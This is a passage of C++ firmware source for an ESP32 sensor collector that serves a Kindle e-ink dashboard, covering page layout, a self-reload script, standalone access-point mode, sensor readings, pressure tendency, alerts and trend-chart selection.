#include "KindleDashboard.h"
#include "../managers/StorageManager.h"   // configFs(): settings live on LittleFS

#ifdef FEATURE_KINDLE_DASHBOARD

#include <Arduino.h>
#include <ESPAsyncWebServer.h>
#include <time.h>
#include <new>
#include <memory>     // shared_ptr — the BMP filler owns its state through one
#include <math.h>

#include "../pipeline/DataPipeline.h"
#include "../pipeline/TrendRing.h"
#include "../utils/MutexGuard.h"
#include "../core/Globals.h"
#include "DashboardStrings.h"
#include "../utils/PosixTz.h"   // tzOffsetAt — TIME_OFF
#include "RefreshCadence.h"
#include "KindleSkin.h"                 // config.kindle -> face, weight, formats
#include "KindleChartBmp.h"             // ChartBmpCtx / ChartBmpReader
#include "KindleSlotStore.h"            // the configurable slot list
#include "KindleFlow.h"                 // where everything goes, for what is on the page
#include "../alerts/AlertEngine.h"       // firingRule
#include "KindleLast.h"                 // each place's last reading, its age, its caption
#include "FormArgs.h"                   // queryArg
#include "KindlePkg.h"                  // PKG_* — the reader's own update
#include "BlockBuf.h"                   // the payload, in small blocks
#include "../utils/JsonResponse.h"      // sendBusyResponse
#include "StringResponse.h"              // the pages, sent without a second copy
#ifdef FEATURE_ESPNOW_INGEST
#  include "../espnow/EspNowIngest.h"   // espnowAnyBatteryWarn()
#endif

#ifdef MODULE_FORECAST_ENABLED
#  include "../modules/ForecastModule.h"
#endif

// The most outlook columns any page sends — ForecastModule::OUTLOOK_N, which a
// build without the module cannot name, and KdFlow::olX's length.
static constexpr int KD_FC_COLS = KDF_OL_MAX;
#ifdef MODULE_FORECAST_ENABLED
static_assert(ForecastModule::OUTLOOK_N == KD_FC_COLS, "outlook columns");
#endif

// Every forecast key, empty. Two callers — a build without the module and a
// page drawn in standalone — and they have to send the same set: a key that
// one of them omits is a key the panel keeps from the LAST payload, which is
// how a forecast that is no longer being drawn goes on being remembered.
// The shell payload's sink: Print over a BlockBuf (handleKindleData).
struct KdPayload : public Print {
    BlockBuf buf;
    WebUnit  unit;      // one of the replies in flight (HeapBudget.h)
    explicit KdPayload(WebUnit&& u) : unit(std::move(u)) {}
    size_t write(uint8_t c) override { return buf.write(&c, 1); }
    size_t write(const uint8_t* p, size_t n) override { return buf.write(p, n); }
};

// The browser pages. A page is built in one String and handed over by move
// (StringResponse.h): beginResponse(code, type, String) copied it, which put
// the dashboard's 7 KB in the heap twice. A response that cannot be had is a
// bare 503, never a dereferenced null.
static void kdSendHtml(AsyncWebServerRequest* req, String&& p) {
    StringResponse* res = new (std::nothrow) StringResponse(200, "text/html", std::move(p));
    if (!res) { req->send(503); return; }
    res->addHeader("Cache-Control", "no-store");
    req->send(res);
}

static void kdSendText(AsyncWebServerRequest* req, const char* line) {
    AsyncWebServerResponse* res = req->beginResponse(200, "text/plain", line);
    if (!res) { req->send(503); return; }
    res->addHeader("Cache-Control", "no-store");
    req->send(res);
}

// The dashboard holds a unit of the heap budget until its last byte is out.
struct KdPageResponse : public StringResponse {
    WebUnit unit;
    KdPageResponse(String&& body, WebUnit&& u)
        : StringResponse(200, "text/html", std::move(body)), unit(std::move(u)) {}
};

// ── Reloading without falling off the page ──────────────────────────────────
//
// A META REFRESH ASKS ONCE. If the collector is restarting at that moment, or
// the WiFi is away, the reader's browser puts its own error page up, and that
// page never asks again: the dashboard stays dead until somebody walks over.
// So the page asks first, in the background, and only reloads once something
// answers; while nothing does it stays up, dimmed after the second miss, with
// the time it is from across its top. ES3, for the reader's old WebKit. A
// browser with no script keeps the meta refresh.
//
// Any status counts as an answer: what is asked is whether there is a collector
// there. On a turned page the strip goes
// into the turned box, or it would be upside down. S, T and L come before it:
// seconds, the page's time, and the words in front of that.
static const char KD_RELOAD_JS[] PROGMEM =
    "(function(){var f=0;function bad(){if(++f==2&&T){var e=document.createElement('div');"
    "e.style.cssText='position:absolute;left:0;top:0;width:100%;background:#000;color:#fff;"
    "font:bold 26px serif;text-align:center;padding:8px 0';"
    "e.appendChild(document.createTextNode(L+' '+T));"
    "var b=document.body,r=b.firstChild,i;if(!r||r.className!='rot')r=b;"
    "for(i=0;i<r.childNodes.length;i++)if(r.childNodes[i].style)r.childNodes[i].style.opacity='.45';"
    "r.appendChild(e)}"
    "setTimeout(ask,15000)}"
    "function ask(){var x=new XMLHttpRequest(),d=0,k=setTimeout(function(){end(0)},20000);"
    "function end(ok){if(d)return;d=1;clearTimeout(k);if(ok)location.reload();"
    "else{try{x.abort()}catch(e){}bad()}}"
    "x.onreadystatechange=function(){if(x.readyState==4)end(x.status)};"
    "try{x.open('HEAD','/kindle/up?'+new Date().getTime(),true);x.send()}catch(e){end(0)}}"
    "setTimeout(ask,S*1000)})()</script>";

static void kdReloadAfter(String& p, uint32_t sec, const char* shownAt) {
    p += F("<noscript><meta http-equiv=\"refresh\" content=\"");
    p += sec;
    p += F("\"></noscript><script>var S=");
    p += sec;
    p += F(",T='");
    p += shownAt;
    p += F("',L='");
    p += kdT("No link since", "Няма връзка от");
    p += F("';");
    p += FPSTR(KD_RELOAD_JS);
}

// No unit, or no heap for the page: a page that asks again in a few seconds.
// A browser shows a bare 503 as an error and stays on it; the e-ink page has
// nobody standing by to press reload.
static void kdSendBusyPage(AsyncWebServerRequest* req) {
    // Small, and still a page that asks again if it comes out short of heap:
    // the refresh is the first thing in it.
    String p;
    p.reserve(1200);
    p += F("<!DOCTYPE html><html><head>");
    kdReloadAfter(p, 5, "");
    p += F("</head><body></body></html>");
    // A String out of heap drops what does not fit: half a script reloads
    // nothing, and this one line always does.
    if (!p.endsWith("</html>"))
        p = "<meta http-equiv=\"refresh\" content=\"5\">";
    AsyncWebServerResponse* res = req->beginResponse(503, "text/html", p);
    if (!res) { req->send(503); return; }
    res->addHeader("Retry-After", String(heapBudgetRetryAfter()));
    res->addHeader("Cache-Control", "no-store");
    req->send(res);
}

static void kdForecastKeysEmpty(Print* s) {
    s->print("FC_SUMMARY=\"\"\nFC_CODE=-1\nFC_ICON=-1\nFC_HIGH=\nFC_LOW=\n"
             "FC_WIND=\nFC_AGE=\"\"\nFC_AGE_MIN=\nFC_SUMMARY_ADVW=0\n");
    for (int i = 0; i < KD_FC_COLS; i++)
        s->printf("FC%d_LABEL=\"\"\nFC%d_LABELW=0\nFC%d_CODE=-1\nFC%d_ICON=-1\n"
                  "FC%d_TEMP=\nFC%d_TEMPW=0\nFC%d_LOW=\n", i, i, i, i, i, i, i);
}

// ---------------------------------------------------------------------------
// Standalone: the page a collector draws when it is the whole network
// ---------------------------------------------------------------------------
// A collector running as its own access point — wifi and ESP-NOW nodes talking
// straight to it, nothing upstream — cannot fetch a forecast. The forecast is
// an eighth of the page, and left in place it is a band of white on the panel
// and a circled question mark in the browser: the one block that is furniture
// rather than information, sitting where the readings could be.
//
// So the band goes and the readings take it: the same eleven places, set large
// enough to read from across a room. See kindle/layout/600x800-standalone.conf
// for where every number lands, and the `.sa` rules in the stylesheet below
// for the browser's half of the same design.
//
// WHAT COUNTS AS "NO FORECAST TO DRAW" is deliberately broader than "no
// internet": a build without the module, an AP with nobody upstream, and a
// forecast nobody has been able to refresh for a quarter of a day are the same
// thing to a reader standing in front of the panel. The last one is a real
// case rather than a hypothetical — a collector that keeps wifi but loses its
// upstream serves a forecast that is still formatted, still plausible, and
// hours stale.
static constexpr uint32_t KD_FORECAST_STALE_S = 6 * 3600;

static bool kdStandalone() {
    #ifdef MODULE_FORECAST_ENABLED
    const auto& fc = forecastModule.snapshot();
    const uint32_t fetchedAt = fc.fetchedAt;
    const bool haveModule = true;
    #else
    const uint32_t fetchedAt = 0;
    const bool haveModule = false;
    #endif
    // The rule itself is in KindleSkin.h, where tests/host/test_kindle_skin.cpp
    // can reach every arm of it without a radio or a network.
    return kdStandaloneDecide(config.kindle.layoutMode, haveModule,
                              apModeTriggered, fetchedAt,
                              (uint32_t)time(nullptr), KD_FORECAST_STALE_S);
}

// The shape a request asks for. The FBInk reader carries its own override —
// LAYOUT= in dash.conf, KUAL's Settings → Screen → Page shape — and sends it as
// ?shape= so the layout is worked out for the page it will actually draw; a
// request that does not say takes the collector's own answer.
static bool kdStandaloneFor(AsyncWebServerRequest* req) {
    if (const String* v = req ? queryArg(req, "shape") : nullptr) {
        if (*v == "normal")     return false;
        if (*v == "standalone") return true;
    }
    return kdStandalone();
}

// Which way up the page is. The FBInk reader can carry its own — ROTATE= in
// dash.conf, KUAL's Settings → Screen → Rotation — and sends it as ?rot= in
// degrees, so the layout is worked out for the page it will actually draw; the
// browser page takes it the same way, for a reader to bookmark. Without one,
// `stored` — the panel's rotation for the FBInk payload, the page's own
// (kdPageRot(), which may differ) for the browser page.
static uint8_t kdRotFor(AsyncWebServerRequest* req, uint8_t stored) {
    if (const String* v = req ? queryArg(req, "rot") : nullptr)
        return kdRotFromDeg(v->toInt(), stored);
    return stored;
}

// ---------------------------------------------------------------------------
// Which reader the page is laid out for
// ---------------------------------------------------------------------------
// THE BROWSER DOES NOT TAKE THE VIEWPORT META. Measured on a Paperwhite 4
// (firmware 5.18.1.1, GET /kindle/probe): devicePixelRatio 2, screen 536x724,
// and a page declared width=600 drawn 600 CSS px wide in a 536 px window —
// cut at the right with a scroll bar under it. So the page is laid out at the
// reader's own width instead, and the browser has nothing left to scale.
//
// That width comes from, in order: ?scr=WxH on the address (what the page's
// own script adds — see kdAutoScript() — or a bookmark); the Device setting;
// and failing both, KINDLE_PAGE_W, the page this always drew.
//
// FITTED, NOT STRETCHED: the design is 600 x 800, and a screen whose usable
// height (less ?bar= or the Bar setting, the browser's own toolbar) is
// shorter than three-quarters of its width gets a narrower page, centred.

/// What one render is laid out at.
struct KdPage {
    int  w        = KINDLE_PAGE_W;   ///< the page, CSS px: what kdPx() scales to
    int  screenW  = 0;               ///< the screen it is centred in; 0 = unknown
};

/// "536x724" — digits, an x, digits, each a size a screen could be.
static bool kdParseScr(const String& v, int& w, int& h) {
    const int x = v.indexOf('x');
    if (x <= 0) return false;
    for (unsigned i = 0; i < v.length(); i++)
        if ((int)i != x && (v[i] < '0' || v[i] > '9')) return false;
    w = v.substring(0, x).toInt();
    h = v.substring(x + 1).toInt();
    return w >= 200 && w <= 4000 && h >= 200 && h <= 4000;
}

static int kdBarFor(AsyncWebServerRequest* req, const KindleConfig& skin) {
    if (const String* b = req ? queryArg(req, "bar") : nullptr) {
        const long v = b->toInt();
        return v < 0 ? 0 : (v > KDEV_BAR_MAX ? KDEV_BAR_MAX : (int)v);
    }
    return skin.browserBar;
}

static KdPage kdPageFor(AsyncWebServerRequest* req, const KindleConfig& skin) {
    KdPage pg;
    int w = 0, h = 0;
    const String* scr = req ? queryArg(req, "scr") : nullptr;
    if (!(scr && kdParseScr(*scr, w, h))) {
        const KdDevice* d = kdDevice(skin.browserDev);
        if (!d) return pg;
        w = d->w; h = d->h;
    }
    const int usable = h - kdBarFor(req, skin);
    int pw = w;
    if (usable > 0 && usable * 600 / 800 < pw) pw = usable * 600 / 800;
    if (pw < 320)  pw = 320;
    if (pw > 2400) pw = 2400;
    pg.w = pw;
    pg.screenW = w;
    return pg;
}

// The width the dashboard declared for this reader, for the pages between two
// of its loads (clear, forecast): a different one leaves the browser zoomed.
static int kdPageViewW(AsyncWebServerRequest* req) {
    const KdPage pg = kdPageFor(req, config.kindle);
    return pg.screenW ? pg.screenW : pg.w;
}

// The ?rot=, ?scr= and ?bar= this request came with, to carry on: every link
// and meta refresh back to /kindle from a bookmarked /kindle?rot=90 has to keep
// the page on its side, or one tap on "refresh" turns it upright — and one
// laid out for this reader's screen has to stay laid out for it. Empty when
// there were none. Each is checked before it is repeated into a page.
static String kdRotArg(AsyncWebServerRequest* req, char sep) {
    String a;
    if (!req) return a;
    if (const String* v = queryArg(req, "rot")) {
        const long deg = v->toInt();
        if (kdRotFromDeg(deg, 0xFF) != 0xFF) {
            a += sep; sep = '&';
            a += F("rot=");
            a += deg;
        }
    }
    int w, h;
    if (const String* v = queryArg(req, "scr")) {
        if (kdParseScr(*v, w, h)) {
            a += sep; sep = '&';
            a += F("scr=");
            a += w; a += 'x'; a += h;
        }
    }
    // Carried as kdBarFor() reads it — held to 0..KDEV_BAR_MAX — so the page
    // a link leads to is laid out with the same bar as the one it is on.
    if (queryArg(req, "bar")) {
        a += sep;
        a += F("bar=");
        a += kdBarFor(req, config.kindle);
    }
    return a;
}

// A reader on auto whose address does not say what it is: ask its browser,
// once, and come back with the answer on the address — which every link and
// refresh then carries (kdRotArg). A browser that runs no script stays on the
// page as it is, at KINDLE_PAGE_W. location.replace, so Back does not return
// to the page that was only ever a question.
static void kdAutoScript(String& p, AsyncWebServerRequest* req, const KindleConfig& skin) {
    if (skin.browserDev != KDEV_AUTO || !req || queryArg(req, "scr")) return;
    p += F("<script>try{var s=window.screen;if(s&&s.width>199&&s.height>199)"
           "location.replace('/kindle?scr='+s.width+'x'+s.height+'");
    p += kdRotArg(req, '&');
    p += F("')}catch(e){}</script>");
}

// The left half of the footer. "Measured on site" is the right thing to say
// about a page whose numbers came over a network from a device on a windowsill;
// on an AP with nothing upstream, the useful sentence is which network this is
// and whether anything is still reporting into it — the two facts a reader has
// no other way to get without a cable or a browser.
static void kdFooterNote(char* buf, size_t n) {
    if (!kdStandalone() || !apModeTriggered) {
        snprintf(buf, n, "%s", KD_T("Measured on site", "Измерено на място"));
        return;
    }
    // THE PANEL'S FOOTER IS 378 px WIDE BEFORE THE STATUS LINE, and FBInk
    // does not clip: a long name would be drawn straight through the battery
    // and the power mode at STAT_X. An SSID is up to 32 characters, so it is
    // taken to 16 — on a UTF-8 boundary, because a name cut inside a two-byte
    // letter draws as a box glyph on both renderers.
    const char* ssid = (strlen(config.network.apSSID) > 0)
                     ? config.network.apSSID : config.deviceName;
    char shortSsid[17];
    size_t cut = 0;
    while (ssid[cut] && cut < sizeof(shortSsid) - 1) cut++;
    while (cut > 0 && ((unsigned char)ssid[cut] & 0xC0) == 0x80) cut--;
    memcpy(shortSsid, ssid, cut);
    shortSsid[cut] = '\0';

    int at = snprintf(buf, n, "AP %s", shortSsid);
    if (at < 0 || (size_t)at >= n) return;

    #ifdef FEATURE_ESPNOW_INGEST
    // The nodes this collector is actually hearing from, and how long ago the
    // most recent of them spoke. Not the station count: a phone on the AP and
    // the Kindle itself are stations, and neither is a reading.
    EspNowNode nodes[ESPNOW_MAX_NODES];
    const int copied = espnowCopyNodes(nodes, ESPNOW_MAX_NODES);
    // THE ONES IT HAS ACTUALLY HEARD FROM, not the ones provisioned. A node
    // paired an hour ago and never seen since is not something reporting into
    // this network, and counting it says the opposite of what the line is for.
    int have = 0;
    uint32_t newest = 0;
    for (int i = 0; i < copied; i++) {
        if (!nodes[i].everSeen) continue;
        have++;
        if (nodes[i].lastSeenMs > newest) newest = nodes[i].lastSeenMs;
    }
    if (have > 0) {
        at += snprintf(buf + at, n - at, KD_T(" · %d node%s", " · %d нод%s"),
                       have, (have == 1) ? "" : KD_T("s", "а"));
        if (at < 0 || (size_t)at >= n) return;
        if (newest) {
            // Minutes up to an hour, then hours — the same shape the page's
            // own age line takes, and it keeps this string short enough for
            // the footer whatever happens to the node.
            const uint32_t mins = (millis() - newest) / 60000u;
            if (mins < 1)       snprintf(buf + at, n - at, KD_T(" · just now", " · току-що"));
            else if (mins < 60) snprintf(buf + at, n - at,
                                         KD_T(" · %lu min ago", " · преди %lu мин"),
                                         (unsigned long)mins);
            else                snprintf(buf + at, n - at,
                                         KD_T(" · %lu h ago", " · преди %lu ч"),
                                         (unsigned long)(mins / 60));
        }
    }
    #endif
}

static constexpr int PAGE_W  = KINDLE_PAGE_W;
#define CHART_W kdPx(560)   // a macro: kdPx() follows the page width of each request
// The chart's height is not a constant any more: it is what the layout had
// left once the readings above it stopped growing — see KindleFlow.h. 220 is
// what it is on the ordinary page, and the least it ever is.

static const char* outdoorSensorId() {
    return (config.kindle.outdoorSensor[0] != '\0') ? config.kindle.outdoorSensor : KINDLE_OUTDOOR_SENSOR;
}

static const char* indoorSensorId() {
    return (config.kindle.indoorSensor[0] != '\0') ? config.kindle.indoorSensor : KINDLE_INDOOR_SENSOR;
}

// ---------------------------------------------------------------------------
// Reading the current values
// ---------------------------------------------------------------------------
struct Latest {
    float    value = NAN;
    uint32_t ts    = 0;
    bool     ok    = false;
    // Carried from the reading rather than configured per slot. A metric's
    // unit is a property of the sensor that produced it — an SDS011 knows its
    // PM is µg/m³ and a BH1750 knows its light is lux — so asking the reader to
    // type it into a slot would be asking them to repeat something the
    // pipeline already knows, and to get it wrong.
    char     unit[12] = {0};
};

static Latest latestOf(const char* sensorId, const char* metric) {
    Latest out;
    SensorReading r;
    // The same 5 ms budget ProcessingTask allows itself: a dashboard render
    // must never be the reason a reading is dropped.
    MutexGuard g(webDataMutex, pdMS_TO_TICKS(5));
    if (g.isLocked() && webRingBuf.findLast(sensorId, metric, r)) {
        out.value = r.value;
        out.ts    = r.timestamp;
        out.ok    = true;
        strncpy(out.unit, r.unit, sizeof(out.unit) - 1);
    }
    return out;
}

// The humidity to show, preferring the self-heating-corrected figure.
//
// A BME280 or BME688 on a board that runs WiFi reads warm, and relative
// humidity is relative TO a temperature — so a warm sensor reports a room
// drier than it is. Both plugins publish "humidity_amb": the same air
// re-expressed at the true ambient temperature, by way of a dew point that is
// invariant under heating the sensor.
//
// Falling back to the raw figure rather than showing nothing: a sensor with no
// correction configured publishes no corrected figure at all (it would be a
// copy of the raw one), and one whose derived pair was dropped as out of range
// still has a humidity worth printing.
static Latest humidityOf(const char* sensorId) {
    Latest corrected = latestOf(sensorId, "humidity_amb");
    if (corrected.ok) return corrected;
    return latestOf(sensorId, "humidity");
}

// The last reading of each place, kept for as long as the collector is up —
// see KindleLast.h for what the ring alone got wrong. Written by
// ProcessingTask and read by the web task, a few words at a time.
static KdLast       s_last[KZ_COUNT];
static portMUX_TYPE s_lastMux = portMUX_INITIALIZER_UNLOCKED;

/// Seconds since boot. Not millis(), which starts again after 49 days.
static uint32_t kdUptime() { return (uint32_t)(esp_timer_get_time() / 1000000); }

void kindleNoteReading(const SensorReading& r) {
    const uint32_t up = kdUptime();
    KindleSlot sl;
    for (int i = 0; i < KZ_COUNT; i++) {
        if (!kdSlotFor(i, r.sensorId, sl)) continue;
        portENTER_CRITICAL(&s_lastMux);
        kdLastOffer(s_last[i], sl, r.sensorId, r.metric, r.unit, r.value, r.timestamp, up);
        portEXIT_CRITICAL(&s_lastMux);
    }
}

/// What a place shows, and into `age` how old it is.
static Latest slotReading(int zone, const KindleSlot& s, uint32_t now, uint32_t& age) {
    const uint32_t key = kdLastKey(s);
    portENTER_CRITICAL(&s_lastMux);
    const KdLast e = s_last[zone];
    portEXIT_CRITICAL(&s_lastMux);
    if (e.key == key) {
        Latest out;
        out.value = e.value;
        out.ts    = e.ts;
        out.ok    = true;
        memcpy(out.unit, e.unit, sizeof(out.unit));
        age = kdHeardAge(e.ts, now, e.heard, kdUptime());
        return out;
    }
    // A place just pointed at a sensor that has not reported since.
    const Latest out = strcmp(s.metric, "humidity") == 0 ? humidityOf(s.sensorId)
                                                         : latestOf(s.sensorId, s.metric);
    age = kdAgeSec(out.ts, now);
    return out;
}

/// How old a reading is, in whichever place it stands.
static uint32_t kdLastAge(const char* sensorId, const char* metric, uint32_t now) {
    const KindleZones& zones = kdSlots();
    for (int i = 0; i < KZ_COUNT; i++)
        if (!strcmp(zones.z[i].sensorId, sensorId) && !strcmp(zones.z[i].metric, metric)) {
            uint32_t age;
            slotReading(i, zones.z[i], now, age);
            return age;
        }
    return kdAgeSec(latestOf(sensorId, metric).ts, now);
}

// ---------------------------------------------------------------------------
// Formatting
// ---------------------------------------------------------------------------
// One decimal by default. A tenth of a degree is the most an e-ink glance can
// use, and two decimals make the big type wrap.
//
// Zero is offered as a setting (config.kindle.tempDecimals) rather than as a
// second opinion about precision: a whole-degree page is a legitimately
// different thing to want from across a room, and the reading it drops was
// never load-bearing. Anything above one is not offered, because the column
// has no room for it.
static void fmtTemp(char* buf, size_t n, float v, int dec = 1) {
    if (!isfinite(v)) { snprintf(buf, n, "--"); return; }
    snprintf(buf, n, dec ? "%.1f" : "%.0f", (double)v);
    kdTrimNegZero(buf);
}

static void fmtInt(char* buf, size_t n, float v) {
    if (!isfinite(v)) { snprintf(buf, n, "--"); return; }
    snprintf(buf, n, "%.0f", (double)v);
    kdTrimNegZero(buf);
}


// ---------------------------------------------------------------------------
// Barometric tendency
// ---------------------------------------------------------------------------
// The three-hour pressure change is the one genuinely predictive number a
// home station can produce, and TrendRing already stores pressure hourly —
// it was simply never shown. Bands follow the usual synoptic convention:
// 1.6 hPa / 3 h is "rapid", 0.5 is the threshold for calling any direction.
// `idx` is the band, 0 rising fast .. 4 falling fast: the page, the panel and
// the place arrows each draw it with their own glyphs, from this one reading
// of the thresholds.
struct Tendency { bool have = false; uint8_t idx = 2; float delta = 0.0f; const char* word = ""; const char* arrow = ""; };

// The same five bands as UTF-8, for the panel and the places: `arrow` above
// is an HTML entity, which only the page can use.
static const char* const KD_TEND_ARROWS[] = { "↑", "↗", "→", "↘", "↓" };

static Tendency pressureTendency(const TrendRing::Hour* h) {
    Tendency t;
    const TrendRing::Hour& now  = h[TrendRing::HOURS - 1];
    const TrendRing::Hour& then = h[TrendRing::HOURS - 4];   // three hours back
    if (now.count == 0 || then.count == 0) return t;

    t.delta = (now.sum / now.count) - (then.sum / then.count);
    t.have  = true;
    if      (t.delta >=  1.6f) { t.idx = 0; t.word = KD_T("rising fast",  "расте бързо"); t.arrow = "&#8593;"; }
    else if (t.delta >=  0.5f) { t.idx = 1; t.word = KD_T("rising",       "расте");       t.arrow = "&#8599;"; }
    else if (t.delta >  -0.5f) { t.idx = 2; t.word = KD_T("steady",       "без промяна"); t.arrow = "&#8594;"; }
    else if (t.delta >  -1.6f) { t.idx = 3; t.word = KD_T("falling",      "пада");        t.arrow = "&#8600;"; }
    else                       { t.idx = 4; t.word = KD_T("falling fast", "пада бързо");  t.arrow = "&#8595;"; }
    return t;
}

// ---------------------------------------------------------------------------
// The trend chart
// ---------------------------------------------------------------------------
// Two series over 24 hours. The outdoor series is drawn as a BAND between its
// hourly min and max with the mean as a solid line through it; indoor is a
// dashed mean line only.
//
// The band is the point. TrendRing keeps min/max per hour precisely so an
// overnight excursion is visible, and a mean-only line throws that away — a
// night that dipped to -3 and recovered by dawn looks identical to one that
// sat at +2. It also costs nothing: the data was already being stored.
//
// The band is a flat #d8d8d8 wash with a #8f8f8f outline. It was hatched at
// first, on the belief that 16-level e-ink dithers mid-greys into noise at
// this size; that was wrong. Flat, well-separated tones each land on their own
// level and render solid, and over a wash the hatch was texture on texture —
// two bands that nearly touch read as one muddy mass.
//
// Gaps break both the band and the lines instead of interpolating. A flat
// line through a four-hour outage reads as "it was steady", which is a lie.
/// Has this series any reading in it at all?
///
/// NOT THE SAME QUESTION AS trendRing.series()'s return, which answers "is this
/// series tracked" — and every one of them is, from kindleTrackTrends() at
/// boot, whether or not a reading has ever arrived. Using that as "there is a
/// line to name" put the chart's key under the "the record fills as readings
/// arrive" note on a fresh boot: two swatches naming two lines that are not
/// drawn, on the one screen this branch exists to keep honest.
static bool seriesHasData(const TrendRing::Hour* h) {
    if (h == nullptr) return false;
    for (int i = 0; i < TrendRing::HOURS; i++) if (h[i].count) return true;
    return false;
}

// ── The first two hours, drawn five minutes at a time ────────────────────
//
// An hourly chart has one point in its first hour and two in its second, so
// a collector that had just started showed an empty chart for an hour and a
// single segment after it. While the hourly record holds two hours or fewer,
// the chart is drawn from TrendRing::recent() instead: the last two hours in
// five-minute buckets, the same 24 points, so every renderer — the page, the
// image and the panel's axis — only relabels its hours as minutes. From the
// third hour on it is the 24-hour chart it always was.
static constexpr int KD_CHART_FINE_HOURS = 2;

// ── Which two lines the desk chart draws ─────────────────────────────────
//
// THE READER CHOOSES THEM, FROM THE PLACES ON THE PAGE (KindleConfig::chartA
// and chartB): the solid line with its low-to-high band, and the dashed one.
// Left at 0 they are what the chart always drew — the outdoor sensor's
// temperature and the indoor sensor's — and a place that is chosen but holds
// nothing falls back the same way, so emptying a place never empties the
// chart. Still two lines and no more: each costs a series in the trend ring.
//
// Two different metrics share no axis — a temperature and a pressure drawn
// to one scale is one flat line and one curve — so then the dashed line is
// drawn to a scale of its own, with its values down the right (`own`).
static_assert(KCHART_PLACES == KZ_COUNT, "KindleConfig::chartA/B count the places");

/// The alert firing on one reading: "> 25" or "-3.6/3h" into `out`, in the
/// unit the page prints the metric in, and the limit as it is measured — not
/// for a change, which has no level on a scale. Untouched for none.
/// A plain humidity is drawn as the corrected one, so a rule on either is its.
static void kdAlertFor(const char* id, const char* metric, uint32_t now, uint8_t pressUnit,
                       char* out, size_t n, float* limit = nullptr) {
    AlertCond c;
    if (!alertEngine.firingRule(id, metric, now, c) &&
        !(strcmp(metric, "humidity") == 0 &&
          alertEngine.firingRule(id, "humidity_amb", now, c))) return;
    const float v = strcmp(metric, "pressure") == 0 ? kdPressureValue(c.value, pressUnit) : c.value;
    if (alertOpIsChange(c.op)) {
        kdAlertChangeText(out, n, c.op == AOP_DROP, v, c.windowS);
        return;
    }
    if (limit) *limit = c.value;
    kdAlertText(out, n, ALERT_OP_NAMES[c.op], v);
}

/// The strip across the top of the page while a rule with the Kindle action
/// is firing: its name, and what its first condition measured. With several,
/// the two newest names and how many more there are.
struct KdBanner {
    char text[112];     ///< "" for none
    char sub[40];       ///< "-4.2 hPa in 3 h", "IAQ 168"; "" with several
};

static void kdBanner(KdBanner& b, const KindleConfig& skin, uint32_t now) {
    b.text[0] = b.sub[0] = '\0';
    AlertShown a[2];
    const int n = alertEngine.showing(now, a, 2);
    if (n == 0) return;
    if (n > 1) {
        const int at = snprintf(b.text, sizeof(b.text), "%s \xC2\xB7 %s", a[0].name, a[1].name);
        if (n > 2 && at > 0 && (size_t)at < sizeof(b.text)) snprintf(b.text + at, sizeof(b.text) - at, " +%d", n - 2);
        return;
    }
    strlcpy(b.text, a[0].name, sizeof(b.text));
    const AlertCond&     c  = a[0].cond;
    if (c.op == AOP_QUIET) {
        kdAlertQuietText(b.sub, sizeof(b.sub), c.last);
        return;
    }
    const KdMetricStyle* st = kdMetricStyle(c.metric);
    const bool  press = strcmp(c.metric, "pressure") == 0;
    const float v     = press ? kdPressureValue(c.last, skin.pressureUnit) : c.last;
    const char* unit  = press ? kdPressureUnitLabel(skin.pressureUnit) : st && st->unit ? st->unit : "";
    if (alertOpIsChange(c.op)) {
        // A storm is a tenth of an inch of mercury: that unit needs three.
        kdAlertMovedText(b.sub, sizeof(b.sub), c.op == AOP_DROP, v,
                         press ? kdPressureDecimals(skin.pressureUnit) + 1 : 1, unit, c.windowS);
        return;
    }
    snprintf(b.sub, sizeof(b.sub), "%s %.*f%s%s", st ? st->label() : c.metric,
             press ? kdPressureDecimals(skin.pressureUnit) : st ? st->decimals : 1, (double)v,
             unit[0] == '\0' || unit[0] == '%' || strncmp(unit, "\xC2\xB0", 2) == 0 ? "" : " ", unit);
}

struct KdChartPick {
    const char* id[2];
    const char* metric[2];
    const char* label[2];   ///< the key's words; nullptr: the old two
    bool        on[2];
    bool        own;        ///< the second line on its own scale
    uint8_t     pressUnit;  ///< KPRESS_*, for a pressure's axis
    float       limit[2];   ///< a firing alert's, as measured, or NaN
    char        alert[2][12];   ///< and as it is said, or "" — kdChartAlerts()
};

static void kdChartPick(const KindleConfig& skin, KdChartPick& p) {
    for (int s = 0; s < 2; s++) {
        const uint8_t v = s ? skin.chartB : skin.chartA;
        p.id[s]     = s ? indoorSensorId() : outdoorSensorId();
        p.metric[s] = "temperature";
        p.label[s]  = nullptr;
        p.limit[s]  = NAN;
        p.alert[s][0] = '\0';
        p.on[s]     = !(s && v == KCHART_NONE);
        if (v >= 1 && v <= KZ_COUNT && kdSlots().z[v - 1].used()) {
            const KindleSlot& sl = kdSlots().z[v - 1];
            p.id[s] = sl.sensorId; p.metric[s] = sl.metric; p.label[s] = kdSlotLabel(sl);   // pointers, no JSON (check_json_char_arrays)
        }
    }
    p.own = p.on[1] && strcmp(p.metric[0], p.metric[1]) != 0;
    p.pressUnit = skin.pressureUnit;
}

static uint32_t kdLastAge(const char* sensorId, const char* metric, uint32_t now);

/// The alerts firing on what the two lines show, for the chart's heading and
/// its rules.
static void kdChartAlerts(KdChartPick& p, uint32_t now) {
    for (int s = 0; s < 2; s++)
        if (p.on[s] && kdAgeState(kdLastAge(p.id[s], p.metric[s], now)) == KDA_FRESH)
            kdAlertFor(p.id[s], p.metric[s], now, p.pressUnit, p.alert[s], sizeof(p.alert[s]), &p.limit[s]);
}

/// "СРЕДНО НАВЪН > 30", for beside the chart's heading; empty for none. The
/// first line's when both have one: there is room for one.
static void kdChartAlertText(char* out, size_t n, const KdChartPick& p) {
    out[0] = '\0';
    const int s = p.alert[0][0] ? 0 : 1;
    if (!p.alert[s][0]) return;
    char t[64];
    snprintf(t, sizeof(t), "%s %s",
             p.label[s] ? p.label[s] : s ? kdT("inside", "вътре") : kdT("outside", "навън"),
             p.alert[s]);
    kdUpperUtf8(out, n, t);
}

/// The two lines' hours, as the ring holds them. haveB is false for none.
static void kdChartSeries(const KdChartPick& p, uint32_t now,
                          TrendRing::Hour* a, TrendRing::Hour* b, bool& haveA, bool& haveB) {
    haveA = trendRing.series(p.id[0], p.metric[0], now, a);
    haveB = p.on[1] && trendRing.series(p.id[1], p.metric[1], now, b);
}

/// A value on the chart's axis, in the units the page prints the metric in:
/// a pressure is converted as its reading is, with a decimal fewer.
static void kdChartAxisLabel(char* buf, size_t n, float v, const KdChartPick& pk, int s) {
    if (strcmp(pk.metric[s], "pressure") == 0) {
        const int d = kdPressureDecimals(pk.pressUnit) - 1;
        snprintf(buf, n, "%.*f", d > 0 ? d : 0, (double)kdPressureValue(v, pk.pressUnit));
        return;
    }
